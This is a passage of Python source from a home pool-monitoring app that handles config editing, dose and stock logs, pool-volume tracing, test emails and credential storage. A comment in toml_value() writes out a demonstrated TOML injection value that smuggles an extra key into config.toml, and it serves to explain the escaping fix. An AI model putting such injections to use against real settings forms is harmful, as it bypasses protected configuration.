    u = _s(v).strip()
    if not u:
        return ""
    if not re.match(r"^https?://[A-Za-z0-9._~-]+(:\d{1,5})?(/[^\s\"\\]*)?$", u):
        return None
    return u


def _ai_url(v):
    """_url(), and also a place the API key may be sent."""
    u = _url(v)
    if not u:
        return u
    from . import assistant
    return None if assistant.endpoint_problem(u) else u


def _token(v, limit):
    """A model name: letters, digits and the punctuation providers actually use."""
    t = _s(v).strip()
    if not t:
        return ""
    return t if re.match(rf"^[A-Za-z0-9._:/-]{{1,{limit}}}$", t) else None


_MISSING = object()


def toml_value(v):
    if isinstance(v, bool):  return "true" if v else "false"
    # A list of names, for [access] written by poolhound.grant. Each element
    # goes through the string path below, so the escaping is the same one.
    if isinstance(v, (list, tuple)):
        return "[" + ", ".join(toml_value(str(x)) for x in v) + "]"
    if isinstance(v, (int,)): return str(v)
    if isinstance(v, float):
        if not math.isfinite(v):
            raise ValueError(f"refusing to write a non-finite value to config: {v!r}")
        # repr-grade, so a value round-trips. "%g" is six significant digits, so
        # 1234567 was silently stored as 1.23457e+06 and read back as 1234570
        # while the response echoed the exact number the owner typed.
        return repr(int(v)) if v.is_integer() else repr(v)
    # ESCAPED IN THE RIGHT ORDER, AND CONTROL CHARACTERS REFUSED.
    #
    # This escaped the quote and nothing else, which made it a TOML INJECTION:
    # a value ending in a backslash closes the string early, because the
    # backslash the writer emits pairs with the one it is escaping and the
    # following quote terminates. DEMONSTRATED, not theorised —
    #
    #   ai_model = "a\\"
    #   evil_injected = 1
    #   #"
    #
    # parses cleanly and lands `evil_injected` in the config. A newline in the
    # value starts a new line in the file, and a trailing `#` comments out the
    # closing quote this function appends.
    #
    # WHY THAT MATTERS MORE THAN "/api/settings NEEDS ADMIN". config.toml holds
    # things the product deliberately does not expose: `[access]` is "not
    # editable through the UI on purpose", and `[paths]` decides where the
    # history lives. A settings field that can write arbitrary keys is a way
    # around both of those, which is exactly the kind of boundary this file is
    # otherwise careful about.
    #
    # The backslash goes FIRST — escaping the quote first would then double the
    # backslash it just introduced.
    out = (str(v).replace("\\", "\\\\").replace('"', '\\"')
           .replace("\n", "\\n").replace("\r", "\\r").replace("\t", "\\t"))
    # Anything still unprintable cannot be escaped into a basic string, and a
    # setting has no business carrying one.
    if re.search(r"[\x00-\x1f\x7f]", out):
        raise ValueError("refusing to write a control character to config")
    return '"' + out + '"'

# "I do not know" has to be expressible. Without this a number typed once could
# never be withdrawn: save_settings treats None as INVALID, so a blank field was
# an error rather than an erasure, and every later figure went on resting on a
# value its owner had tried to take back. Only the optional keys accept it.
CLEAR = object()

def edit_toml(path, updates):
    """Rewrite `key = value` in place, per section, preserving everything else.

    Serialised: this reads the whole file, edits lines and writes it back, so two
    overlapping saves — two browser tabs, or a save landing while another key is
    written — could lose an update or interleave into a config.toml that no
    longer parses. An unparseable config is not a small failure: config.load()
    runs per connection, so the site stops answering entirely, and the file is on
    the share where a container rebuild will not replace it.

    Sections are tracked as the file is walked so `host` under [aqualink] is not
    confused with a `host` that might one day exist elsewhere. A key that is not
    present in its section is appended to that section rather than to the end of
    the file, where it would silently land in whatever section came last.
    """
    with locking.exclusive(os.path.dirname(os.path.abspath(path)) or ".", "config"):
        return _edit_toml(path, updates)

DROP = object()          # marks a line to remove rather than rewrite

def _edit_toml(path, updates):
    lines = open(path).read().split("\n")
    section, seen = "", set()
    for i, line in enumerate(lines):
        m = re.match(r"\s*\[([^\]]+)\]", line)
        if m:
            section = m.group(1).strip()
            continue
        m = re.match(r"(\s*)([A-Za-z_][A-Za-z0-9_]*)(\s*=\s*)(.*)$", line)
        if not m:
            continue
        key = m.group(2)
        if (section, key) in updates:
            val = updates[(section, key)]
            # Keep any trailing comment: it is usually the reason for the value.
            comment = ""
            cm = re.search(r"(\s+#.*)$", m.group(4))
            if cm: comment = cm.group(1)
            lines[i] = (DROP if val is CLEAR else
                        f"{m.group(1)}{key}{m.group(3)}{toml_value(val)}{comment}")
            seen.add((section, key))

    for (sec, key), val in updates.items():
        # Clearing a key that is not there is already done.
        if (sec, key) in seen or val is CLEAR:
            continue
        try:
            at = next(i for i, l in enumerate(lines) if re.match(rf"\s*\[{re.escape(sec)}\]", l))
        except StopIteration:
            lines += [f"", f"[{sec}]", f"{key} = {toml_value(val)}"]
            continue
        end = at + 1
        while end < len(lines) and not re.match(r"\s*\[", lines[end]):
            end += 1
        lines.insert(end, f"{key} = {toml_value(val)}")

    # Written via a UNIQUELY named temporary file and renamed, so an interrupted
    # save cannot leave a half-written config that no collector can parse — and
    # two overlapping saves cannot interleave into one shared ".tmp" and rename
    # the result over the real file. That produced a config.toml that would not
    # parse, which takes the whole site down (config.load() runs per connection)
    # and survives a container rebuild, because the file is on the share.
    lines = [l for l in lines if l is not DROP]
    body = "\n".join(lines)

    # PARSE WHAT IS ABOUT TO BE WRITTEN, AND COMPARE IT TO WHAT WAS ASKED FOR.
    #
    # The escaping in toml_value() is the specific fix; this is the general one,
    # and it is the half that will still hold when somebody finds the next way
    # to smuggle a delimiter through. A settings save may change exactly the
    # keys it was given — a value that alters any OTHER key, or adds one, or
    # makes the file unparseable, is refused before it reaches the disk.
    #
    # config.toml holds `[access]`, which this product says is "not editable
    # through the UI on purpose", and `[paths]`, which decides where an
    # irreplaceable history lives. Neither is a thing a text field should be
    # able to reach, and until this check existed one could.
    try:
        after = tomllib.loads(body)
    except Exception as e:                                    # noqa: BLE001
        raise ValueError(
            f"refusing to write a config.toml that will not parse ({e}). "
            f"No setting is worth a file no collector can read.")
    before = {}
    try:
        with open(path, "rb") as f:
            before = tomllib.load(f)
    except Exception:                                         # noqa: BLE001
        before = {}

    def _flat(d, pre=()):
        out = {}
        for k, v in (d or {}).items():
            out.update(_flat(v, pre + (k,)) if isinstance(v, dict)
                       else {pre + (k,): v})
        return out

    asked = {(sec, key) for (sec, key) in updates}
    changed = set()
    fb, fa = _flat(before), _flat(after)
    for k in set(fb) | set(fa):
        if fb.get(k, _MISSING) != fa.get(k, _MISSING):
            # The section as a header spells it -- "anomaly.left_on" for a
            # nested table -- because that is how `updates` names it.
            changed.add((".".join(k[:-1]), k[-1]) if len(k) >= 2 else k)
    stray = sorted(changed - asked)
    if stray:
        raise ValueError(
            f"refusing this save: it would also change "
            f"{', '.join('.'.join(k) for k in stray)}, which it was not asked "
            f"to touch. A setting that can rewrite another key is a way around "
            f"every boundary config.toml holds.")

    locking.replace_atomically(path, lambda f: f.write(body))

# Defined in chemicals.py, which bin/chem also imports. It was declared here and
# declared AGAIN, six columns long, in chem.py -- so whichever of the two
# writers created chemicals.csv decided its header and the other corrupted every
# row it appended. Two writers of one file cannot each hold their own opinion of
# its shape.
CHEM_COLS = CH.CHEM_COLS

def log_chemical(data, cfg, who="local"):
    """Serialised against the other chemicals.csv writers. See locking.py.

    Logging appends while editing and deleting rewrite the whole file, so an
    append landing inside a rewrite was dropped: the browser was shown "logged"
    and the estimated effect, and the row was not there afterwards. Nine
    concurrent logs, six rows. The lock covers the read AND the write, because
    it is the gap between them that loses the row.
    """
    with locking.exclusive(config.data_dir(cfg), "chemicals"):
        return _log_chemical(data, cfg, who)

def _log_chemical(data, cfg, who="local"):
    from . import render
    chem = _s(data.get("chemical")).strip()
    if chem not in CH.CHEMICALS:
        return None, f"unknown chemical {chem!r}"
    amount = _num(data.get("amount"))
    if amount is None:
        return None, "amount is not a number"
    if not (amount > 0) or amount != amount or amount in (float("inf"),):
        return None, "amount must be greater than zero"
    unit = _s(data.get("unit")).strip()
    if unit not in CH.units_for(chem):
        return None, f"{unit!r} is not a unit for a {CH.CHEMICALS[chem]['phase']}"
    # The same bound the EDIT route applies. It used to live only there, so this
    # route accepted 5,000 gal of acid and reported -202,511 ppm of alkalinity as
    # an estimate -- and then refused to let anybody edit the row it had just
    # written, because the bound on the way back in was stricter than the one on
    # the way out. chemicals.py owns dose arithmetic, so it owns this too.
    ok, why = CH.plausible_amount(chem, amount, unit)
    if not ok:
        return None, why
    pct = _num(data.get("pct"))
    if pct is None:
        return None, "strength is not a number"
    if not (0 < pct <= 100):
        return None, "strength must be between 0 and 100"

    ts = _s(data.get("ts")).strip()
    when = None
    for fmt in ("%Y-%m-%dT%H:%M", "%Y-%m-%dT%H:%M:%S"):
        try:
            when = dt.datetime.strptime(ts, fmt); break
        except ValueError:
            pass
    # An EMPTY field means "log this now", which is the ordinary case and right.
    # A field that was filled in and could not be parsed is a different thing
    # entirely, and it used to land here as `or now()`: the dose was written at
    # the wrong time and reported as a success, in the one log the whole fitting
    # premise rests on. Silently moving somebody's timestamp is worse than
    # refusing it, because nothing downstream can tell it happened.
    if when is None and ts:
        return None, (f"could not read the time {ts!r} — expected "
                      f"YYYY-MM-DDTHH:MM. Leave it empty to log it as now.")
    when = when or dt.datetime.now()
    # A dose cannot have been added in the future; accepting one would put an
    # effect before its cause in every join the model does.
    if when > dt.datetime.now() + render.CLOCK_SKEW:
        return None, "that time is in the future"

    row = {"ts": when.astimezone().strftime("%Y-%m-%dT%H:%M:%S%z"),
           "chemical": chem, "amount": f"{amount:g}", "unit": unit,
           "pct": f"{pct:g}", "note": _s(data.get("note")).strip()[:200],
           "by": who, "id": CH.new_id()}

    # Migrate, then append -- log_chemical already holds the chemicals lock, so
    # this is append_LOCKED and not append_row. locking.exclusive() is NOT
    # re-entrant (flock is per open file description), and a comment here used
    # to claim it was; taking it again would have blocked for the full fifteen
    # seconds and then blamed a second writer that does not exist.
    # This used to be a bare append, so every install whose chemicals.csv
    # predates the `by` column got a 7-field row under a 6-field header on the
    # very next dose: the API answered 200 with the estimated effect, the page
    # showed the dose, and the attribution fell into an unnamed overflow column.
    out = os.path.join(config.data_dir(cfg), "chemicals.csv")
    locking.append_locked(out, CHEM_COLS, row)

    # A HISTORY THAT RECORDS DELETIONS AND NOT CREATIONS IS HALF A HISTORY.
    # dose.edit and dose.delete both wrote an audit row and dose.log did not, so
    # the trail could show a dose being removed with no record of it ever having
    # been added — and chemicals.csv's own `by` column is the only other source.
    # The id in the id COLUMN. dose.log passed none at all, so every dose row
    # ever written had it empty, while dose.edit and dose.delete smuggled it
    # into `object` as "ts [id]" — three spellings for one fact, and audit.py's
    # own comment says the column exists precisely so `object` is not
    # overloaded. Two doses logged in the same second were addressable in
    # chemicals.csv and byte-identical in the permanent record.
    audit.record("dose.log", row["ts"],
                 f"{row['amount']} {row['unit']} {row['chemical']} @ {row['pct']}%"
                 + (f" — {row['note']}" if row["note"] else ""),
                 by=who, cfg=cfg, id=row.get("id", ""))

    # Through config.volume(), which answers None when nobody has said how big
    # the pool is. This reached past it into the raw config and defaulted to
    # 15,000, so an unconfigured install was handed an estimated effect on a
    # notional pool and the page presented it as a fact about the reader's.
    gal = config.volume(cfg)
    return {"logged": row,
            # Returned so the caller that just logged it can address it without
            # a second lookup -- the one identity of this row, not its minute.
            "id": row["id"],
            "effects": CH.effects(chem, amount, unit, pct, gal) if gal else None,
            "gallons_known": gal is not None}, None


def find_dose(rows, data, cfg):
    """The one row an edit or a delete names, or (None, why).

    THE CALLER MUST HOLD THE CHEMICALS LOCK. ensure_ids() may write, and the
    read that chose the row and the write that changes it have to be one
    operation for the same reason logging does.

    `id` first and `ts` still accepted: the page addresses rows by timestamp
    today and an install is not re-rendered by this change. A ts that names one
    row is as good an answer as an id; a ts that names several is the defect
    this exists to end, and it now refuses with the ids rather than with
    nothing, so there is a way out of it from the same screen.

    Returns (row, None) or (None, message).
    """
    from . import render
    ident = _s(data.get("id")).strip()
    if ident:
        hit = [r for r in rows if (r.get("id") or "").strip() == ident]
        if not hit:
            return None, "no entry with that id"
        if len(hit) > 1:                      # ensure_ids makes this unreachable
            return None, f"{len(hit)} entries share that id"
        return hit[0], None
    ts = _s(data.get("ts")).strip()
    if not ts:
        return None, "no timestamp given"
    hit = [r for r in rows if r.get("ts") == ts]
    if not hit:
        return None, "no entry with that timestamp"
    if len(hit) > 1:
        return None, (
            f"{len(hit)} entries share that timestamp. The dose form records to "
            f"the minute, so this is two doses logged in the same one — say which "
            f"by its id: "
            + ", ".join(f"{(r.get('id') or '?')} ({r.get('amount','')} "
                        f"{r.get('unit','')} {r.get('chemical','')})" for r in hit))
    return hit[0], None

def delete_chemical(data, cfg, who="local"):
    """Serialised against the other chemicals.csv writers. See locking.py.

    Logging appends while editing and deleting rewrite the whole file, so an
    append landing inside a rewrite was dropped: the browser was shown "logged"
    and the estimated effect, and the row was not there afterwards. Nine
    concurrent logs, six rows. The lock covers the read AND the write, because
    it is the gap between them that loses the row.
    """
    with locking.exclusive(config.data_dir(cfg), "chemicals"):
        return _delete_chemical(data, cfg, who)

def _delete_chemical(data, cfg, who="local"):
    """Remove one logged dose, identified by its own id.

    A log you can only append to is a log that permanently carries its own
    typos, and a fabricated 24 fl oz of acid is worse for the fit than no row at
    all — the model would attribute a real pH change to a dose that never
    happened. So this exists, it matches on the row's id rather than on a row
    index (indices shift as rows are added) or on its timestamp (two doses in
    one minute share one), and it refuses to run if the match is not exactly one
    row.
    """
    out = os.path.join(config.data_dir(cfg), "chemicals.csv")
    if not os.path.exists(out):
        return None, "nothing logged yet"
    rows = list(csv.DictReader(open(out)))
    # Before the match, so the ids a refusal names are the ids on disk. A row
    # written before the column existed, or by bin/chem, has none until here.
    if CH.ensure_ids(rows):
        locking.rewrite_locked(out, CHEM_COLS, rows)
    gone, why = find_dose(rows, data, cfg)
    if why:
        return None, why
    ts = gone.get("ts", "")
    keep = [r for r in rows if r is not gone]
    # Migrate, then rewrite -- one call, so an unknown column on disk refuses
    # here exactly as it does when a dose is appended. This rebuilt the file
    # from CHEM_COLS alone and silently deleted anything else.
    locking.rewrite_locked(out, CHEM_COLS, keep)
    audit.record("dose.delete", ts,
                 f"{gone.get('amount','')} {gone.get('unit','')} "
                 f"{gone.get('chemical','')}".strip(),
                 by=who, cfg=cfg, id=gone.get("id", ""))
    return {"deleted": ts, "id": gone.get("id", ""),
            "remaining": len(keep)}, None


# ------------------------------------------------------------------ stock
# Purchases and stocktakes. stock.py owns the shape, the validation and the
# arithmetic; these three only take the lock, find the row and write. Under a
# lock of their own, "stock", for the reason the dose routes take "chemicals":
# an append landing inside a rewrite is a row the browser was told about and
# the file does not hold.
#
# Editable in place, like a dose and unlike a lab result: these rows are OUR
# record of something we did, and nothing will put a wrong amount back.

def _stock_path(cfg):
    return os.path.join(config.data_dir(cfg), STOCK.FILE)


def log_stock(data, cfg, who="local"):
    from . import render
    with locking.exclusive(config.data_dir(cfg), "stock"):
        row, why = STOCK.validate(data, dt.datetime.now(), render.when, render.CLOCK_SKEW)
        if why:
            return None, why
        row.update({"by": who, "id": CH.new_id()})
        locking.append_locked(_stock_path(cfg), STOCK.COLS, row)
    audit.record(f"stock.{row['kind']}", row["ts"], STOCK.describe(row),
                 by=who, cfg=cfg, id=row["id"])
    return {"logged": row, "id": row["id"]}, None


def edit_stock(data, cfg, who="local"):
    from . import render
    out = _stock_path(cfg)
    with locking.exclusive(config.data_dir(cfg), "stock"):
        if not os.path.exists(out):
            return None, "nothing recorded yet"
        rows = list(csv.DictReader(open(out, newline="")))
        if CH.ensure_ids(rows):
            locking.rewrite_locked(out, STOCK.COLS, rows)
        target, why = find_dose(rows, data, cfg)
        if why:
            return None, why
        # `ts` in the body names the row (find_dose's fallback); a new time
        # arrives as new_ts, the way the dose edit takes it.
        body = {k: v for k, v in data.items() if k not in ("ts", "id")}
        if data.get("new_ts"):
            body["ts"] = data["new_ts"]
        row, why = STOCK.validate(body, dt.datetime.now(), render.when, render.CLOCK_SKEW, target)
        if why:
            return None, why
        row["by"] = who
        locking.rewrite_locked(out, STOCK.COLS,
                               [row if r is target else r for r in rows])
    audit.record("stock.edit", target.get("ts", ""), STOCK.describe(row),
                 by=who, cfg=cfg, id=row.get("id", ""))
    return {"edited": row["ts"], "id": row.get("id", "")}, None


def delete_stock(data, cfg, who="local"):
    out = _stock_path(cfg)
    with locking.exclusive(config.data_dir(cfg), "stock"):
        if not os.path.exists(out):
            return None, "nothing recorded yet"
        rows = list(csv.DictReader(open(out, newline="")))
        if CH.ensure_ids(rows):
            locking.rewrite_locked(out, STOCK.COLS, rows)
        gone, why = find_dose(rows, data, cfg)
        if why:
            return None, why
        keep = [r for r in rows if r is not gone]
        locking.rewrite_locked(out, STOCK.COLS, keep)
    audit.record("stock.delete", gone.get("ts", ""), STOCK.describe(gone),
                 by=who, cfg=cfg, id=gone.get("id", ""))
    return {"deleted": gone.get("ts", ""), "id": gone.get("id", ""),
            "remaining": len(keep)}, None

def compute_pool_shape(data, cfg):
    """Work out the volume and show the reasoning, without adopting it.

    Calculating and committing were the same action, which meant the only way to
    see how a number was arrived at was to already be using it. That is backwards
    for a figure every dose calculation multiplies through — you want to look at
    the breakdown, disagree with a depth, and try again before anything changes.
    """
    data = clean_shape(data)
    err = _validate_shape(data)
    if err:
        return None, err
    result, e2 = pool_shape.compute(data)
    if e2:
        return None, e2
    out = {k: v for k, v in result.items() if k != "shape"}
    out["shape_summary"] = result.get("shape")
    out["saved"] = False
    return out, None


# THE FIELDS A POOL SHAPE HAS, and what each one is. save_pool_shape stored
# `dict(data)` -- whatever the browser posted, any key, any size, any type --
# into pool_shape.json, which the private page reads back and renders. A record
# that is shown later is kept to what the tracer and the stock-design form
# actually send, typed, and nothing else.
_SHAPE_NUM = ("shallow_ft", "deep_ft", "lobe_near_ft", "lobe_far_ft", "uniform_ft",
              "flat_shallow", "flat_deep", "ledge_sqft", "ledge_depth_ft",
              "ft_per_px", "length_ft", "width_ft", "spa_gallons", "preview_gallons")
_SHAPE_CAMERA = ("img_w", "img_h", "focal35", "height_ft", "tilt_deg", "roll_deg")
_SHAPE_SPA_NUM = ("depth_ft", "bench_width_ft", "bench_depth_ft", "step_sqft",
                  "step_depth_ft")
_SHAPE_MODELS = ("linear", "lobes", "constant")


def _shape_num(v):
    if isinstance(v, bool) or not isinstance(v, (int, float)):
        return None
    return v if math.isfinite(v) and abs(v) <= 1e7 else None


def _shape_points(v, most):
    """A list of at most `most` [x, y] number pairs, or None."""
    if not isinstance(v, list) or len(v) > most:
        return None
    out = []
    for p in v:
        if not isinstance(p, (list, tuple)) or len(p) != 2:
            return None
        x, y = _shape_num(p[0]), _shape_num(p[1])
        if x is None or y is None:
            return None
        out.append([x, y])
    return out


def clean_shape(data):
    """Only the known keys of a pool shape, each of its own type.

    Unknown keys are dropped and so is a known key of the wrong type -- the
    browser sends null for an empty number field, which must not refuse the
    save. A malformed outline is left out and then refused by _validate_shape
    for lacking one, so the caller still gets the reason.
    """
    if not isinstance(data, dict):
        return {}
    out = {}
    for k in _SHAPE_NUM:
        n = _shape_num(data.get(k))
        if n is not None:
            out[k] = n
    if isinstance(data.get("flip"), bool):
        out["flip"] = data["flip"]
    if data.get("model") in _SHAPE_MODELS:
        out["model"] = data["model"]
    t = data.get("template")
    if t not in (None, "", False):
        # Kept as given when it is text, so _validate_shape names the unknown
        # design; anything else is refused there as not a design at all.
        out["template"] = t[:64] if isinstance(t, str) else f"<{type(t).__name__}>"
    pts = _shape_points(data.get("points"), 500)
    if pts is not None:
        out["points"] = pts
    elif "points" in data:
        out["points"] = "invalid"
    r = data.get("rectify")
    if isinstance(r, dict):
        src, dst = _shape_points(r.get("src"), 4), _shape_points(r.get("dst"), 4)
        if src and dst:
            out["rectify"] = {"src": src, "dst": dst}
    c = data.get("camera")
    if isinstance(c, dict):
        cam = {k: _shape_num(c.get(k)) for k in _SHAPE_CAMERA}
        out["camera"] = {k: v for k, v in cam.items() if v is not None}
    s = data.get("spa")
    if isinstance(s, dict):
        spa = {k: _shape_num(s.get(k)) for k in _SHAPE_SPA_NUM}
        spa = {k: v for k, v in spa.items() if v is not None}
        sp = _shape_points(s.get("points"), 500)
        if sp is not None:
            spa["points"] = sp
        if isinstance(s.get("unit_feet"), bool):
            spa["unit_feet"] = s["unit_feet"]
        out["spa"] = spa
    return out

def _validate_shape(data):
    """Store a traced outline and adopt the volume it implies.

    The browser previews the same figure live so it moves as the outline is
    dragged, but the number written here is recomputed from the raw inputs on
    this side, and that is the one that counts. A preview and a stored value
    that quietly disagree is the sort of bug found months later by someone
    wondering why the dashboard reports a figure the tool never showed them —
    so the two are compared and the difference is returned rather than hidden.

    The inputs are kept alongside the answer so the outline can be reopened and
    adjusted. Redoing the whole trace to move one point would guarantee it never
    gets refined.
    """
    # Two ways in: a traced outline, or a stock design plus dimensions. The
    # validation has to know that, or the design route is rejected for lacking
    # points it was never going to have.
    if data.get("template"):
        from . import templates as TPL
        if data["template"] not in TPL.TEMPLATES:
            return f"unknown design {data['template']!r}"
        for k in ("length_ft", "width_ft"):
            v = data.get(k)
            if not isinstance(v, (int, float)) or not (0 < v <= 200):
                return f"{k.replace('_ft','')} must be between 0 and 200 feet"
    else:
        pts = data.get("points")
        if not isinstance(pts, list) or len(pts) > 500:
            return "expected a list of at most 500 traced points"
        for p in pts:
            if (not isinstance(p, (list, tuple)) or len(p) != 2
                    or not all(isinstance(c, (int, float)) for c in p)):
                return "each point must be a pair of numbers"
    return None

def save_pool_shape(data, cfg, who="local"):
    # Cleaned BEFORE it is computed, so the stored inputs and the computed
    # answer are the same record. preview_gallons is a question about this
    # request, not part of the pool, and is not stored.
    data = clean_shape(data)
    err = _validate_shape(data)
    if err:
        return None, err
    result, err = pool_shape.compute(data)
    if err:
        return None, err

    record = {k: v for k, v in data.items() if k != "preview_gallons"}
    record["computed"] = result
    record["saved"] = dt.datetime.now().strftime("%Y-%m-%dT%H:%M:%S%z")
    pool_shape.save(record, cfg)

    # Pool and spa are kept as separate figures, and whether the total includes
    # the spa is a plumbing question rather than a geometric one: a spa that
    # spills over continuously shares one body of water with the pool and every
    # dose is diluted by both, while one isolated behind a valve is a second
    # pool that happens to be nearby. Storing them apart means that decision can
    # be changed later without re-tracing anything.
    spa_gal = round((result.get("spa") or {}).get("gallons", 0))
    pool_gal = round(result.get("pool_only_gallons", result["gallons"]))
    shares = bool(cfg.get("pool", {}).get("spa_shares_water", True))
    gal = combined_volume(pool_gal, spa_gal, shares)
    # WHO RE-TRACED THE POOL. This route rewrites volume_gallons — the number
    # every dose calculation multiplies through — and recorded nothing at all,
    # so a figure that had moved could not be attributed to anybody, while a
    # settings save that changed the same key was audited. It took no `who`
    # either: the dispatch handed self.whoami() to chemical, control, reading,
    # lab-correction and settings, and to nothing else.
    was = num_or_none((cfg.get("pool") or {}).get("volume_gallons"))
    audit.record("pool_shape", "pool.volume_gallons",
                 f"{'' if was is None else f'{was:g} -> '}{gal:g} gal "
                 f"(pool {pool_gal:g} + spa {spa_gal:g}, "
                 f"{'shared' if shares else 'spa isolated'})",
                 by=who, cfg=cfg)
    edit_toml(cfg["_source"], {("pool", "volume_gallons"): gal,
                               ("pool", "pool_only_gallons"): pool_gal,
                               ("pool", "spa_gallons"): spa_gal,
                               # Traced from a photograph with one measured
                               # distance is still an estimate — a good one, but
                               # the pages should keep saying so until the acid
                               # response measures the volume directly.
                               ("pool", "volume_estimated"): True})
    # Return the whole analysis, not a summary of it. The page has a verdict
    # block built to explain the classification, the pool/spa split, the bench,
    # the comparison against length x width and where the uncertainty comes from
    # — and a trimmed response left it with nothing to say, which is a subtler
    # version of computing the thing and throwing it away.
    out = {k: v for k, v in result.items() if k != "shape"}
    out["shape_summary"] = result.get("shape")
    out["saved_volume_gallons"] = gal
    out["saved_pool_gallons"] = pool_gal
    out["saved_spa_gallons"] = spa_gal
    out["spa_shares_water"] = shares
    preview = data.get("preview_gallons")
    if isinstance(preview, (int, float)) and preview > 0:
        drift = abs(preview - result["gallons"]) / result["gallons"] * 100
        if drift > 1.0:
            out["preview_disagreed_pct"] = round(drift, 1)
    return out, None

def send_test_notification(data, cfg, who="local"):
    """Prove the channel works before it is needed.

    Discovering that mail was misconfigured at the moment the chlorine is gone is
    the worst possible time to discover it, and SMTP fails for a dozen mundane
    reasons — wrong port, an account password where an app password is required,
    two-factor. So the server's own rejection text is passed back rather than
    flattened into "failed", because that text is usually the fix.
    """
    from . import watch
    which = _s(data.get("channel") or "email").lower()
    # This sends mail from the household's SMTP account, to the household's
    # address list, and recorded nothing. "Who made this account send mail" is
    # exactly the question audit.py says it exists to answer months later.
    audit.record("notify.test", which, "requested", by=who, cfg=cfg)
    # EMAIL IS THE ONE CHANNEL. A desktop channel existed for running this on a
    # workstation; poolhound runs on the server and the Pi, where it reached
    # nobody, so it is gone and a request naming it is answered, not guessed.
    if which != "email":
        return None, f"no such channel: {which[:20]}"
    n = cfg.get("notify", {})
    if not n.get("email"):
        return None, "email is switched off — turn it on and save first"
    # ONE copy of this message, in mail.py. The comment that used to sit here
    # explained that the other copy -- bin/watch --test-email -- described the
    # sender differently from the envelope. It did, for as long as there were
    # two copies to disagree.
    from poolhound import mail
    ok, err = watch.send_email(cfg, mail.test_alert(cfg))
    if ok:
        return {"sent": True, "channel": "email", "to": n.get("email_to")}, None
    hint = ""
    if "Application-specific password" in str(err) or "5.7.9" in str(err):
        hint = (" Gmail needs an app password rather than the account password: "
                "myaccount.google.com/apppasswords")
    return None, f"{err}{hint}"

# What a manual refresh can run, and what each one costs. The cost column is the
# whole reason this is not one button: WaterGuru asks for no more than a call or
# two daily, and Leslie's means logging in as a browser.
#
# THE CONTROLLER IS NOT HERE, AND CANNOT BE. It was the first and
# cheapest-looking entry -- "free, it is a local HTTP call" -- and on the server
# that call is one this host has no route to make, by design: the panel has no
# authentication of its own, so nothing reaches inward and the Pi pushes out
# instead. The button therefore had exactly one possible outcome, a paragraph
# explaining why it could not work, which had to be special-cased in the
# handler below. A control whose only behaviour is to explain itself is not a
# control. There is nothing to refresh: samples arrive on their own every
# fifteen minutes, and the Collection tab says when the last one did.
#
# min_manual_h IS HOW SOON A MANUAL PULL MAY FOLLOW ANY ATTEMPT, scheduled or
# not, read from runs.csv so a restart does not hand it back. The list of
# sources was not even de-duplicated: ["waterguru"] * 5000 ran the collector
# five thousand times on one press, against a vendor that asks for two calls a
# day. Four hours still lets a person fetch the test the schedule missed (the
# 2026-11-11 case cadence.py describes) and refuses a loop.
REFRESHABLE = {
    "waterguru": {"script": "wg-collect", "label": "WaterGuru",
                  "cost": "spends one of the two API calls a day upstream asks for",
                  "free": False, "min_manual_h": 4},
    "leslies":   {"script": "leslies",    "label": "Leslie's",
                  "cost": "logs in as a browser; returns the whole history anyway",
                  "free": False, "min_manual_h": 1},
}

# One manual pull per source at a time, in this process.
_refreshing = {k: threading.Lock() for k in REFRESHABLE}


def refresh_too_soon(key, runs, now=None):
    """Why `key` may not be pulled by hand right now, or None.

    `runs` is runlog.rows(): newest first. Skipped and refused rows are not
    attempts -- they spent nothing -- so only ok and failed count.
    """
    spec = REFRESHABLE[key]
    now = now or dt.datetime.now().astimezone()
    for r in runs or []:
        if r.get("tool") != spec["script"] or r.get("outcome") not in ("ok", "failed"):
            continue
        try:
            at = dt.datetime.strptime(r.get("at") or "", "%Y-%m-%dT%H:%M:%S%z")
        except ValueError:
            continue
        age_h = (now - at).total_seconds() / 3600
        if 0 <= age_h < spec["min_manual_h"]:
            mins = int((spec["min_manual_h"] - age_h) * 60) + 1
            return (f"{spec['label']} was pulled {int(age_h * 60)} minute(s) ago; "
                    f"a manual pull waits {spec['min_manual_h']} hour(s) after "
                    f"any pull ({spec['cost']}). Try again in about {mins} minute(s).")
        return None
    return None

def save_credential(data, cfg):
    """Store one service login, encrypted.

    The password arrives over loopback HTTP, which is acceptable only because
    that socket is unreachable from the network and every write already carries
    the session token and an origin check. It is never echoed back — not masked,
    not truncated, not its length — and never written to the log, which is why
    this endpoint returns a status rather than the record it just saved.
    """
    svc = _s(data.get("service")).strip()
    if svc not in vault.SERVICES:
        return None, f"unknown service {svc!r}"
    user = _s(data.get("username")).strip()
    pw = _s(data.get("password"))
    # Where it goes is the caller's choice, and both are real answers: the vault
    # for anything that can use it, a plain file for a deployment that cannot —
    # a collector running as another user, a host with no managed identity. The page states the trade rather than hiding the option.
    store = _s(data.get("store") or "vault").strip()
    if store not in ("vault", "file"):
        return None, f"unknown store {store!r}"
    # INSIDE THE try, WHICH IS THE WHOLE OF ONE DEFECT. drop() reads the store
    # before it writes, so on a vault whose key no longer opens it this raised
    # VaultError from OUTSIDE the only handler: the socket closed with no HTTP
    # status, the browser's fetch() rejected with a bare network error, and the
    # page went on showing the message that told the reader to enter the
    # passwords again — the one thing this route existed to let them do.
    # Measured on a sandboxed server with one byte of vault.enc flipped: Forget
    # answered nothing at all (curl exit 52); it now answers 200.
    try:
        if data.get("forget"):
            vault.drop(svc)
            return {"forgotten": svc, "status": vault.status()}, None
        if not user:
            return None, "a username is needed"
        # A BLANK PASSWORD IS "LEAVE IT AS IT IS", which is what the field's own
        # placeholder promises. vault.put() keeps the stored one and refuses
        # only when there is nothing to keep. A plain FILE has no stored half to
        # keep — it is two lines, written whole — so that store still needs both.
        if not pw and store == "file":
            return None, ("a credential file is written whole, so it needs the "
                          "password as well — there is no stored half to keep. "
                          "Save to the vault to change only the username.")
        if len(user) > 320 or len(pw) > 1024:
            return None, "that is longer than any real credential"
        if store == "file":
            # THE KEY THE REST OF THE PRODUCT READS. This looked the path up
            # under cfg["smtp"]["credentials"], a section that exists in no
            # config.toml, no config.DEFAULTS and nowhere else in the
            # repository, so it was always None: every file-store save of the
            # mail password landed on the built-in ~/.poolhound_smtp while
            # watch.py went on reading notify.smtp_credentials — the key the
            # Settings form beside this one edits. One accessor answers "where
            # does this service's credential file live" now.
            written = vault.put_file(svc, user, pw,
                                     vault.credential_file(svc, cfg) or None)
            return {"saved": svc, "store": "file", "path": written,
                    "status": vault.status()}, None
        where = vault.put(svc, user, pw)
    except vault.VaultError as e:
        return None, str(e)
    # Drop any cached Key Vault copy of this service before reporting status.
